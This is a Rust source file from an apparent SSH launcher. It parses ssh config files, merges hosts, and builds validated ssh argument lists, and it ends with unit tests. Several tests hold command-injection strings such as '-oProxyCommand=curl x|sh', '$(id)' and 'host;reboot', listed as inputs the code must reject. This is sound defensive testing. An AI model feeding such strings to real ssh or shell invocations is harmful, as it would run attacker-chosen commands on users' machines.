use std::collections::HashSet;
use std::io::Read;
use std::path::{Path, PathBuf};

use monkeyshell_config::{SshHost, SshIssue, check_extra_args_structure, parse_destination, valid_host, valid_user};

const MAX_CONFIG_BYTES: u64 = 512 * 1024;
const MAX_LINE_LEN: usize = 4096;
const MAX_INCLUDE_DEPTH: usize = 8;
const MAX_FILES: usize = 128;
const MAX_CONFIG_HOSTS: usize = 2048;
const MAX_ALIAS_LEN: usize = 128;
const MAX_GLOB_MATCHES: usize = 256;

#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub(crate) struct ConfigHost {
    pub(crate) alias: String,
    pub(crate) hostname: Option<String>,
    pub(crate) user: Option<String>,
    pub(crate) port: Option<u16>,
    pub(crate) proxy_jump: Option<String>,
    pub(crate) proxy_command: Option<String>,
    pub(crate) identity_files: Vec<String>,
}

#[cfg(test)]
thread_local! {
    pub(crate) static TEST_SSH_DIR: std::cell::RefCell<Option<PathBuf>> = const { std::cell::RefCell::new(None) };
}

#[cfg(test)]
pub(crate) fn ssh_dir() -> Option<PathBuf> {
    TEST_SSH_DIR.with(|dir| dir.borrow().clone())
}

#[cfg(not(test))]
pub(crate) fn ssh_dir() -> Option<PathBuf> {
    let home = std::env::var_os("HOME").or_else(|| std::env::var_os("USERPROFILE")).filter(|home| !home.is_empty())?;
    Some(PathBuf::from(home).join(".ssh"))
}

fn is_launchable_alias(alias: &str) -> bool {
    !alias.is_empty()
        && alias.len() <= MAX_ALIAS_LEN
        && !alias.starts_with('-')
        && !alias.chars().any(|c| matches!(c, '*' | '?' | '!'))
        && alias.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | '@' | '%' | '+' | ':'))
}

fn split_keyword(line: &str) -> Option<(String, &str)> {
    let line = line.trim_start();
    let end = line.find(|c: char| c.is_whitespace() || c == '=').unwrap_or(line.len());
    if end == 0 {
        return None;
    }
    let keyword = line[..end].to_ascii_lowercase();
    let rest = line[end..].trim_start();
    let rest = rest.strip_prefix('=').unwrap_or(rest).trim();
    Some((keyword, rest))
}

fn split_values(text: &str) -> Vec<String> {
    let mut values = Vec::new();
    let mut current = String::new();
    let mut in_quote = false;
    let mut started = false;
    for c in text.chars() {
        match c {
            '"' => {
                in_quote = !in_quote;
                started = true;
            }
            '#' if !in_quote && !started => break,
            c if c.is_whitespace() && !in_quote => {
                if started {
                    values.push(std::mem::take(&mut current));
                    started = false;
                }
            }
            c => {
                current.push(c);
                started = true;
            }
        }
    }
    if started {
        values.push(current);
    }
    values
}

pub(crate) fn glob_match(pattern: &str, text: &str) -> bool {
    let pattern: Vec<char> = pattern.chars().collect();
    let text: Vec<char> = text.chars().collect();
    let (mut p, mut t) = (0usize, 0usize);
    let (mut star, mut mark) = (None::<usize>, 0usize);
    while t < text.len() {
        if p < pattern.len() && (pattern[p] == '?' || pattern[p] == text[t]) && pattern[p] != '*' {
            p += 1;
            t += 1;
        } else if p < pattern.len() && pattern[p] == '*' {
            star = Some(p);
            mark = t;
            p += 1;
        } else if let Some(star_at) = star {
            p = star_at + 1;
            mark += 1;
            t = mark;
        } else {
            return false;
        }
    }
    while p < pattern.len() && pattern[p] == '*' {
        p += 1;
    }
    p == pattern.len()
}

fn has_glob(text: &str) -> bool {
    text.contains(['*', '?'])
}

fn expand_include(pattern: &str, ssh_dir: &Path, home: Option<&Path>) -> Vec<PathBuf> {
    let resolved: PathBuf = if let Some(rest) = pattern.strip_prefix("~/") {
        match home {
            Some(home) => home.join(rest),
            None => return Vec::new(),
        }
    } else if Path::new(pattern).is_absolute() {
        PathBuf::from(pattern)
    } else {
        ssh_dir.join(pattern)
    };
    let mut current: Vec<PathBuf> = vec![PathBuf::new()];
    for component in resolved.components() {
        let name = component.as_os_str().to_string_lossy().into_owned();
        let mut next = Vec::new();
        for base in &current {
            if !has_glob(&name) {
                next.push(base.join(component.as_os_str()));
                continue;
            }
            let Ok(entries) = std::fs::read_dir(base) else {
                continue;
            };
            let mut names: Vec<String> = entries
                .flatten()
                .filter_map(|entry| entry.file_name().into_string().ok())
                .filter(|entry| !entry.starts_with('.') && glob_match(&name, entry))
                .collect();
            names.sort();
            next.extend(names.into_iter().map(|entry| base.join(entry)));
        }
        next.truncate(MAX_GLOB_MATCHES);
        current = next;
    }
    current.retain(|path| path.is_file());
    current
}

struct Parser<'a> {
    ssh_dir: &'a Path,
    home: Option<PathBuf>,
    hosts: Vec<ConfigHost>,
    active: Vec<usize>,
    stack: Vec<PathBuf>,
    files_read: usize,
}

impl Parser<'_> {
    fn host_index(&mut self, alias: &str) -> Option<usize> {
        if let Some(index) = self.hosts.iter().position(|host| host.alias == alias) {
            return Some(index);
        }
        if self.hosts.len() >= MAX_CONFIG_HOSTS {
            return None;
        }
        self.hosts.push(ConfigHost { alias: alias.to_string(), ..ConfigHost::default() });
        Some(self.hosts.len() - 1)
    }

    fn parse_file(&mut self, path: &Path) {
        if self.stack.len() >= MAX_INCLUDE_DEPTH || self.files_read >= MAX_FILES {
            return;
        }
        let canonical = std::fs::canonicalize(path).unwrap_or_else(|_| path.to_path_buf());
        if self.stack.contains(&canonical) {
            return;
        }
        let mut bytes = Vec::new();
        let read = std::fs::File::open(path).and_then(|file| file.take(MAX_CONFIG_BYTES).read_to_end(&mut bytes));
        if read.is_err() {
            return;
        }
        self.files_read += 1;
        self.stack.push(canonical);
        let text = String::from_utf8_lossy(&bytes).into_owned();
        for line in text.lines() {
            if line.len() > MAX_LINE_LEN {
                continue;
            }
            self.parse_line(line);
        }
        self.stack.pop();
    }

    fn parse_line(&mut self, line: &str) {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            return;
        }
        let Some((keyword, rest)) = split_keyword(trimmed) else {
            return;
        };
        match keyword.as_str() {
            "host" => {
                self.active.clear();
                for pattern in split_values(rest) {
                    if is_launchable_alias(&pattern)
                        && let Some(index) = self.host_index(&pattern)
                        && !self.active.contains(&index)
                    {
                        self.active.push(index);
                    }
                }
            }
            "match" => self.active.clear(),
            "include" => {
                for pattern in split_values(rest) {
                    let files = expand_include(&pattern, self.ssh_dir, self.home.as_deref());
                    for file in files {
                        self.parse_file(&file);
                    }
                }
            }
            "hostname" | "user" | "port" | "proxyjump" | "proxycommand" | "identityfile" => {
                self.apply(&keyword, rest);
            }
            _ => {}
        }
    }

    fn apply(&mut self, keyword: &str, rest: &str) {
        let value = if keyword == "proxycommand" {
            rest.trim().to_string()
        } else {
            match split_values(rest).into_iter().next() {
                Some(value) => value,
                None => return,
            }
        };
        if value.is_empty() || value.chars().any(|c| c.is_control()) {
            return;
        }
        for index in self.active.clone() {
            let host = &mut self.hosts[index];
            match keyword {
                "hostname" if host.hostname.is_none() => host.hostname = Some(value.clone()),
                "user" if host.user.is_none() => host.user = Some(value.clone()),
                "port" if host.port.is_none() => host.port = value.parse::<u16>().ok().filter(|port| *port != 0),
                "proxyjump" if host.proxy_jump.is_none() => host.proxy_jump = Some(value.clone()),
                "proxycommand" if host.proxy_command.is_none() => host.proxy_command = Some(value.clone()),
                "identityfile" if host.identity_files.len() < 8 => host.identity_files.push(value.clone()),
                _ => {}
            }
        }
    }
}

pub(crate) fn parse_ssh_config(ssh_dir: &Path) -> Vec<ConfigHost> {
    let home = ssh_dir.parent().map(Path::to_path_buf);
    let mut parser = Parser { ssh_dir, home, hosts: Vec::new(), active: Vec::new(), stack: Vec::new(), files_read: 0 };
    parser.parse_file(&ssh_dir.join("config"));
    parser.hosts
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum HostOrigin {
    Config,
    Saved,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct SshEntry {
    pub(crate) name: String,
    pub(crate) origin: HostOrigin,
    pub(crate) host: String,
    pub(crate) user: Option<String>,
    pub(crate) port: Option<u16>,
    pub(crate) jump: Option<String>,
    pub(crate) identity_file: Option<String>,
    pub(crate) proxy_command: Option<String>,
    pub(crate) extra_args: Vec<String>,
    pub(crate) notes: String,
}

impl SshEntry {
    fn from_config(host: &ConfigHost) -> SshEntry {
        SshEntry {
            name: host.alias.clone(),
            origin: HostOrigin::Config,
            host: host.hostname.clone().unwrap_or_else(|| host.alias.clone()),
            user: host.user.clone(),
            port: host.port,
            jump: host.proxy_jump.clone(),
            identity_file: host.identity_files.first().cloned(),
            proxy_command: host.proxy_command.clone(),
            extra_args: Vec::new(),
            notes: String::new(),
        }
    }

    fn from_saved(host: &SshHost) -> SshEntry {
        SshEntry {
            name: host.name.clone(),
            origin: HostOrigin::Saved,
            host: host.host.clone(),
            user: host.user.clone(),
            port: host.port,
            jump: host.jump.clone(),
            identity_file: host.identity_file.clone(),
            proxy_command: None,
            extra_args: host.extra_args.clone(),
            notes: host.notes.clone(),
        }
    }

    pub(crate) fn destination(&self) -> String {
        let mut text = String::new();
        if let Some(user) = &self.user {
            text.push_str(user);
            text.push('@');
        }
        text.push_str(&self.host);
        if let Some(port) = self.port {
            text.push(':');
            text.push_str(&port.to_string());
        }
        text
    }

    pub(crate) fn search_text(&self) -> String {
        format!("{} {} {}", self.name, self.host, self.user.as_deref().unwrap_or(""))
    }
}

pub(crate) fn merge_hosts(config_hosts: &[ConfigHost], saved: &[SshHost]) -> Vec<SshEntry> {
    let mut entries: Vec<SshEntry> = saved.iter().map(SshEntry::from_saved).collect();
    let mut taken: HashSet<String> = entries.iter().map(|entry| entry.name.to_lowercase()).collect();
    for host in config_hosts {
        if taken.insert(host.alias.to_lowercase()) {
            entries.push(SshEntry::from_config(host));
        }
    }
    entries.sort_by_key(|entry| (entry.name.to_lowercase(), entry.origin == HostOrigin::Config));
    entries
}

pub(crate) fn load_entries(ssh_dir: Option<&Path>, saved: &[SshHost]) -> Vec<SshEntry> {
    let config_hosts = ssh_dir.map(parse_ssh_config).unwrap_or_default();
    merge_hosts(&config_hosts, saved)
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct SshLaunch {
    pub(crate) argv: Vec<String>,
    pub(crate) title: String,
}

pub(crate) fn launch_for(entry: &SshEntry) -> Result<SshLaunch, SshIssue> {
    let mut argv = vec!["ssh".to_string()];
    match entry.origin {
        HostOrigin::Config => {
            if !is_launchable_alias(&entry.name) {
                return Err(SshIssue::InvalidHost);
            }
            argv.push("--".into());
            argv.push(entry.name.clone());
        }
        HostOrigin::Saved => {
            if !valid_host(&entry.host) {
                return Err(SshIssue::InvalidHost);
            }
            if entry.user.as_deref().is_some_and(|user| !valid_user(user)) {
                return Err(SshIssue::InvalidUser);
            }
            if let Some(port) = entry.port {
                if port == 0 {
                    return Err(SshIssue::InvalidPort);
                }
                argv.push("-p".into());
                argv.push(port.to_string());
            }
            if let Some(jump) = entry.jump.as_deref() {
                if !monkeyshell_config::valid_jump(jump) {
                    return Err(SshIssue::InvalidJump);
                }
                argv.push("-J".into());
                argv.push(jump.to_string());
            }
            if let Some(identity) = entry.identity_file.as_deref() {
                if !monkeyshell_config::valid_identity_path(identity) {
                    return Err(SshIssue::InvalidIdentity);
                }
                argv.push("-i".into());
                argv.push(identity.to_string());
            }
            check_extra_args_structure(&entry.extra_args)?;
            argv.extend(entry.extra_args.iter().cloned());
            argv.push("--".into());
            argv.push(match &entry.user {
                Some(user) => format!("{user}@{}", entry.host),
                None => entry.host.clone(),
            });
        }
    }
    Ok(SshLaunch { argv, title: entry.name.clone() })
}

pub(crate) fn quick_connect(text: &str) -> Result<SshLaunch, SshIssue> {
    let destination = parse_destination(text)?;
    let mut argv = vec!["ssh".to_string()];
    if let Some(port) = destination.port {
        argv.push("-p".into());
        argv.push(port.to_string());
    }
    argv.push("--".into());
    let title = match &destination.user {
        Some(user) => format!("{user}@{}", destination.host),
        None => destination.host.clone(),
    };
    argv.push(title.clone());
    Ok(SshLaunch { argv, title })
}

pub(crate) fn resolve_target(text: &str, entries: &[SshEntry]) -> Result<SshLaunch, SshIssue> {
    let wanted = text.trim();
    if let Some(entry) = entries.iter().find(|entry| entry.name == wanted).or_else(|| entries.iter().find(|entry| entry.name.eq_ignore_ascii_case(wanted))) {
        return launch_for(entry);
    }
    quick_connect(wanted)
}

pub(crate) fn list_text(entries: &[SshEntry]) -> String {
    let mut lines = Vec::new();
    for entry in entries {
        let origin = match entry.origin {
            HostOrigin::Config => "config",
            HostOrigin::Saved => "saved",
        };
        let mut line = format!("{}\t{}\t{}", entry.name, entry.destination(), origin);
        if let Some(jump) = &entry.jump {
            line.push_str(&format!("\tjump={jump}"));
        }
        lines.push(line);
    }
    lines.join("\n")
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::test_support::TestDir;

    fn write(dir: &Path, name: &str, text: &str) {
        let path = dir.join(name);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, text).unwrap();
    }

    fn parse(text: &str) -> Vec<ConfigHost> {
        let dir = TestDir::new("sshparse");
        let ssh = dir.path().join(".ssh");
        write(&ssh, "config", text);
        parse_ssh_config(&ssh)
    }

    fn aliases(hosts: &[ConfigHost]) -> Vec<&str> {
        hosts.iter().map(|host| host.alias.as_str()).collect()
    }

    #[test]
    fn a_basic_config_yields_each_host_with_its_options() {
        let hosts = parse(
            "# comment\nHost prod web\n  HostName 10.0.0.5\n  User deploy\n  Port 2222\n  ProxyJump bastion\n  IdentityFile ~/.ssh/id_work\n  IdentityFile ~/.ssh/id_other\n\nHost db\n    HostName=db.internal\n    ProxyCommand nc -X 5 -x proxy:1080 %h %p\n",
        );
        assert_eq!(aliases(&hosts), ["prod", "web", "db"]);
        assert_eq!(hosts[0].hostname.as_deref(), Some("10.0.0.5"));
        assert_eq!(hosts[0].user.as_deref(), Some("deploy"));
        assert_eq!(hosts[0].port, Some(2222));
        assert_eq!(hosts[0].proxy_jump.as_deref(), Some("bastion"));
        assert_eq!(hosts[0].identity_files, ["~/.ssh/id_work", "~/.ssh/id_other"]);
        assert_eq!(hosts[1].hostname.as_deref(), Some("10.0.0.5"));
        assert_eq!(hosts[2].hostname.as_deref(), Some("db.internal"));
        assert_eq!(hosts[2].proxy_command.as_deref(), Some("nc -X 5 -x proxy:1080 %h %p"));
    }

    #[test]
    fn wildcard_and_negated_patterns_are_not_launchable_hosts() {
        let hosts = parse("Host *\n  User root\nHost *.corp web?\n  Port 1\nHost !secret ok\n  Port 2\nHost real *.x\n  Port 3\n");
        assert_eq!(aliases(&hosts), ["ok", "real"]);
        assert_eq!(hosts[0].port, Some(2));
        assert_eq!(hosts[1].port, Some(3));
    }

    #[test]
    fn the_first_value_of_an_option_wins_like_ssh() {
        let hosts = parse("Host a\n  User one\n  User two\nHost a\n  User three\n  Port 9\n");
        assert_eq!(hosts.len(), 1);
        assert_eq!(hosts[0].user.as_deref(), Some("one"));
        assert_eq!(hosts[0].port, Some(9));
    }

    #[test]
    fn match_blocks_do_not_leak_into_the_previous_host() {
        let hosts = parse("Host a\n  User one\nMatch host b\n  User leaked\n");
        assert_eq!(hosts[0].user.as_deref(), Some("one"));
    }

    #[test]
    fn broken_lines_and_bad_values_are_tolerated() {
        let hosts = parse("Host a\n  Port notanumber\n  =\n  HostName\n  \x07\x01 weird\nHost\nHost b\n  Port 0\n  User \"q u\"\n");
        assert_eq!(aliases(&hosts), ["a", "b"]);
        assert_eq!(hosts[0].port, None);
        assert_eq!(hosts[0].hostname, None);
        assert_eq!(hosts[1].port, None);
        assert_eq!(hosts[1].user.as_deref(), Some("q u"));
    }

    #[test]
    fn aliases_that_could_not_be_passed_safely_are_skipped() {
        let hosts = parse("Host \"a b\" -oProxyCommand=x good;bad good\n  Port 1\n");
        assert_eq!(aliases(&hosts), ["good"]);
    }

    #[test]
    fn include_follows_relative_paths_and_globs_in_sorted_order() {
        let dir = TestDir::new("sshinclude");
        let ssh = dir.path().join(".ssh");
        write(&ssh, "config", "Host first\n  Port 1\nInclude conf.d/*.conf extra\nHost last\n  Port 3\n");
        write(&ssh, "conf.d/b.conf", "Host from-b\n  Port 22\n");
        write(&ssh, "conf.d/a.conf", "Host from-a\n  Port 22\n");
        write(&ssh, "conf.d/skip.txt", "Host skipped\n");
        write(&ssh, "extra", "Host from-extra\n");
        let hosts = parse_ssh_config(&ssh);
        assert_eq!(aliases(&hosts), ["first", "from-a", "from-b", "from-extra", "last"]);
    }

    #[test]
    fn include_supports_absolute_and_home_relative_paths() {
        let dir = TestDir::new("sshabs");
        let ssh = dir.path().join(".ssh");
        let other = dir.path().join("other.conf");
        write(dir.path(), "other.conf", "Host abs\n");
        write(dir.path(), "home.conf", "Host homed\n");
        write(&ssh, "config", &format!("Include {}\nInclude ~/home.conf\n", other.display()));
        assert_eq!(aliases(&parse_ssh_config(&ssh)), ["abs", "homed"]);
    }

    #[test]
    fn include_loops_and_self_includes_terminate() {
        let dir = TestDir::new("sshloop");
        let ssh = dir.path().join(".ssh");
        write(&ssh, "config", "Host root\nInclude config\nInclude b\n");
        write(&ssh, "b", "Host in-b\nInclude config\nInclude b\n");
        let hosts = parse_ssh_config(&ssh);
        assert_eq!(aliases(&hosts), ["root", "in-b"]);
    }

    #[test]
    fn a_deep_include_chain_is_cut_off() {
        let dir = TestDir::new("sshdeep");
        let ssh = dir.path().join(".ssh");
        write(&ssh, "config", "Include c0\n");
        for index in 0..40 {
            write(&ssh, &format!("c{index}"), &format!("Host h{index}\nInclude c{}\n", index + 1));
        }
        let hosts = parse_ssh_config(&ssh);
        assert!(!hosts.is_empty() && hosts.len() <= MAX_INCLUDE_DEPTH);
    }

    #[test]
    fn missing_unreadable_and_binary_files_never_panic() {
        let dir = TestDir::new("sshbad");
        let ssh = dir.path().join(".ssh");
        assert!(parse_ssh_config(&ssh).is_empty());
        std::fs::create_dir_all(&ssh).unwrap();
        std::fs::create_dir_all(ssh.join("config")).unwrap();
        assert!(parse_ssh_config(&ssh).is_empty());
        std::fs::remove_dir_all(ssh.join("config")).unwrap();
        std::fs::write(ssh.join("config"), [0xff, 0xfe, 0x00, b'H', b'o', b's', b't', b' ', 0xff, b'\n']).unwrap();
        let _ = parse_ssh_config(&ssh);
        write(&ssh, "config", "Include /no/such/file\nInclude /no/such/*/x\nInclude\n");
        assert!(parse_ssh_config(&ssh).is_empty());
    }

    #[test]
    fn a_huge_line_is_ignored() {
        let long = format!("Host a\n  HostName {}\nHost b\n", "x".repeat(10_000));
        let hosts = parse(&long);
        assert_eq!(aliases(&hosts), ["a", "b"]);
        assert_eq!(hosts[0].hostname, None);
    }

    #[test]
    fn glob_matching_handles_star_and_question_mark() {
        assert!(glob_match("*.conf", "a.conf"));
        assert!(glob_match("a?c", "abc"));
        assert!(!glob_match("a?c", "ac"));
        assert!(glob_match("*", ""));
        assert!(glob_match("a*b*c", "aXXbYYc"));
        assert!(!glob_match("a*b", "acd"));
    }

    fn saved(name: &str, host: &str) -> SshHost {
        SshHost::new(name, host)
    }

    #[test]
    fn saved_hosts_win_over_config_hosts_with_the_same_name_and_the_list_is_sorted() {
        let config = parse("Host Zeta\nHost beta\n  HostName cfg.example\nHost alpha\n");
        let mut mine = saved("Beta", "mine.example");
        mine.user = Some("me".into());
        let entries = merge_hosts(&config, &[saved("gamma", "g.example"), mine]);
        let names: Vec<&str> = entries.iter().map(|entry| entry.name.as_str()).collect();
        assert_eq!(names, ["alpha", "Beta", "gamma", "Zeta"]);
        assert_eq!(entries[1].origin, HostOrigin::Saved);
        assert_eq!(entries[1].host, "mine.example");
    }

    fn argv(entry: &SshEntry) -> Vec<String> {
        launch_for(entry).unwrap().argv
    }

    #[test]
    fn config_aliases_launch_as_ssh_dash_dash_alias() {
        let entries = merge_hosts(&parse("Host prod\n  HostName 1.2.3.4\n"), &[]);
        assert_eq!(argv(&entries[0]), ["ssh", "--", "prod"]);
        assert_eq!(launch_for(&entries[0]).unwrap().title, "prod");
    }

    #[test]
    fn saved_hosts_build_a_structured_argv() {
        let mut host = saved("web", "web.example");
        host.user = Some("root".into());
        host.port = Some(2200);
        host.jump = Some("gw,ops@gw2:2201".into());
        host.identity_file = Some("~/.ssh/key with space".into());
        host.extra_args = vec!["-o".into(), "ServerAliveInterval=30".into(), "-A".into()];
        let entries = merge_hosts(&[], &[host]);
        assert_eq!(
            argv(&entries[0]),
            [
                "ssh",
                "-p",
                "2200",
                "-J",
                "gw,ops@gw2:2201",
                "-i",
                "~/.ssh/key with space",
                "-o",
                "ServerAliveInterval=30",
                "-A",
                "--",
                "root@web.example"
            ]
        );
    }

    #[test]
    fn a_hostile_saved_host_never_reaches_an_argv() {
        for bad_host in ["a b", "a;b", "$(id)", "a\nb", "`id`", "-oProxyCommand=x", "a|b", "a&b", "a'b", "a\"b", "a\\b", ""] {
            let entries = merge_hosts(&[], &[saved("x", bad_host)]);
            assert!(launch_for(&entries[0]).is_err(), "{bad_host:?}");
        }
        let mut host = saved("x", "ok.example");
        host.user = Some("-oProxyCommand=x".into());
        assert_eq!(launch_for(&merge_hosts(&[], &[host])[0]), Err(SshIssue::InvalidUser));
        let mut host = saved("x", "ok.example");
        host.jump = Some("a;b".into());
        assert_eq!(launch_for(&merge_hosts(&[], &[host])[0]), Err(SshIssue::InvalidJump));
        let mut host = saved("x", "ok.example");
        host.identity_file = Some("k\nx".into());
        assert_eq!(launch_for(&merge_hosts(&[], &[host])[0]), Err(SshIssue::InvalidIdentity));
        let mut host = saved("x", "ok.example");
        host.extra_args = vec!["-v".into(), "evil".into()];
        assert_eq!(launch_for(&merge_hosts(&[], &[host])[0]), Err(SshIssue::InvalidExtraArgs));
    }

    #[test]
    fn a_hostile_config_alias_is_never_launched() {
        let entry = SshEntry {
            name: "-oProxyCommand=x".into(),
            origin: HostOrigin::Config,
            host: "x".into(),
            user: None,
            port: None,
            jump: None,
            identity_file: None,
            proxy_command: None,
            extra_args: Vec::new(),
            notes: String::new(),
        };
        assert!(launch_for(&entry).is_err());
    }

    #[test]
    fn quick_connect_builds_an_argv_with_a_dash_dash_guard() {
        let launch = quick_connect("deploy@web.example:2222").unwrap();
        assert_eq!(launch.argv, ["ssh", "-p", "2222", "--", "deploy@web.example"]);
        assert_eq!(launch.title, "deploy@web.example");
        assert_eq!(quick_connect("web.example").unwrap().argv, ["ssh", "--", "web.example"]);
        assert_eq!(quick_connect("[::1]:22").unwrap().argv, ["ssh", "-p", "22", "--", "::1"]);
    }

    #[test]
    fn quick_connect_rejects_injection_attempts() {
        for bad in [
            "host with spaces",
            "host;reboot",
            "$(id)",
            "`id`",
            "host\nrm",
            "-oProxyCommand=curl x|sh",
            "-o ProxyCommand=x",
            "-oProxyCommand=x@host",
            "user@host -p 1",
            "host:22:33x",
            "a@b@c;d",
            "host\u{0}x",
            "host\r",
        ] {
            assert!(quick_connect(bad).is_err(), "{bad:?}");
        }
    }

    #[test]
    fn resolve_target_prefers_known_names_then_falls_back_to_a_destination() {
        let entries = merge_hosts(&parse("Host prod\n"), &[saved("my box", "box.example")]);
        assert_eq!(resolve_target("prod", &entries).unwrap().argv, ["ssh", "--", "prod"]);
        assert_eq!(resolve_target("PROD", &entries).unwrap().argv, ["ssh", "--", "prod"]);
        assert_eq!(resolve_target("my box", &entries).unwrap().argv.last().unwrap(), "box.example");
        assert_eq!(resolve_target("me@new.example:22", &entries).unwrap().argv.last().unwrap(), "me@new.example");
        assert!(resolve_target("nope nope", &entries).is_err());
    }

    #[test]
    fn the_list_text_shows_name_destination_and_origin() {
        let entries = merge_hosts(&parse("Host prod\n  HostName 1.2.3.4\n  User u\n  Port 22\n  ProxyJump gw\n"), &[saved("zed", "z.example")]);
        assert_eq!(list_text(&entries), "prod\tu@1.2.3.4:22\tconfig\tjump=gw\nzed\tz.example\tsaved");
    }

    #[test]
    fn search_text_covers_name_host_and_user() {
        let entries = merge_hosts(&parse("Host prod\n  HostName 1.2.3.4\n  User deploy\n"), &[]);
        let text = entries[0].search_text();
        assert!(text.contains("prod") && text.contains("1.2.3.4") && text.contains("deploy"));
    }
}
